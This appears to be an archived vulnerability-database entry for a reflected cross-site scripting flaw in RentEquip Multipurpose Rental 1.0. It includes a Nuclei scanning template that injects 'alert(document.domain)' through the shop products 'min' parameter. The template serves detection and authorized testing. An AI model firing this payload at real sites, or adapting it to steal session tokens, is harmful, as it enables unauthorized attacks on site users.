---
title: 'rentequip-xss: RentEquip Multipurpose Rental 1.0 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: RentEquip Multipurpose Rental
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/rentequip-xss.yaml
biupoc_url: https://poc.biu.life/ti/BuKv3x4dqNaJ81s9uG3_UuRK9IXD-PEdJJUlBXhzZVcQMU2gl5ijf3Vp3loy9aYxeuauipIgr_4yg_PhiZ-g5ZSc_0L30i-bURRIaQcd7OxmQp7ueSQDbg
references:
- https://sploitus.com/exploit?id=PACKETSTORM:173002
- https://packetstormsecurity.com/files/173002/RentEquip-Multipurpose-Rental-1.0-Cross-Site-Scripting.html
- https://www.linkedin.com/posts/shreateh_rentequip-multipurpose-rental-10-cross-site-activity-7277080870270685184-yOyP
- https://www.openbugbounty.org/reports/4522312/
- https://codecanyon.kreativdev.com/rentequip/
- https://s4e.io/tools/rentequip-multipurpose-rental-cross-site-scripting
---

# rentequip-xss: RentEquip Multipurpose Rental 1.0 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BuKv3x4dqNaJ81s9uG3_UuRK9IXD-PEdJJUlBXhzZVcQMU2gl5ijf3Vp3loy9aYxeuauipIgr_4yg_PhiZ-g5ZSc_0L30i-bURRIaQcd7OxmQp7ueSQDbg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：RentEquip Multipurpose Rental
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: rentequip-xss

info:
  name: RentEquip Multipurpose Rental 1.0 - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://vulners.com/packetstorm/PACKETSTORM:173002
    - https://www.exploitalert.com/view-details.html?id=39611
    - https://codecanyon.net/user/kreativdev/portfolio
  metadata:
    verified: true
    max-request: 1
  tags: xss,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/shop/products?category=cordless-tools&min=1026553%3balert(document.domain)%2f%2f772"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "rentequip") && contains(body, "1026553;alert(document.domain)//772")'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 4a0a00473045022012efe26549622bc12039d5d40a3338c514a1654cf8a88f897ffc91ff583bad5c022100cb45c52f01b19030ebd3ae3e8ec15f64b44e70fa06120c44851614c3ba5d9da7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rentequip-xss-rentequip-multipurpose-rental-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_rentequip-xss-rentequip-multipurpose-rental-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/rentequip-xss.yaml
- https://sploitus.com/exploit?id=PACKETSTORM:173002
- https://packetstormsecurity.com/files/173002/RentEquip-Multipurpose-Rental-1.0-Cross-Site-Scripting.html
- https://www.linkedin.com/posts/shreateh_rentequip-multipurpose-rental-10-cross-site-activity-7277080870270685184-yOyP
- https://www.openbugbounty.org/reports/4522312/
- https://codecanyon.kreativdev.com/rentequip/
- https://s4e.io/tools/rentequip-multipurpose-rental-cross-site-scripting
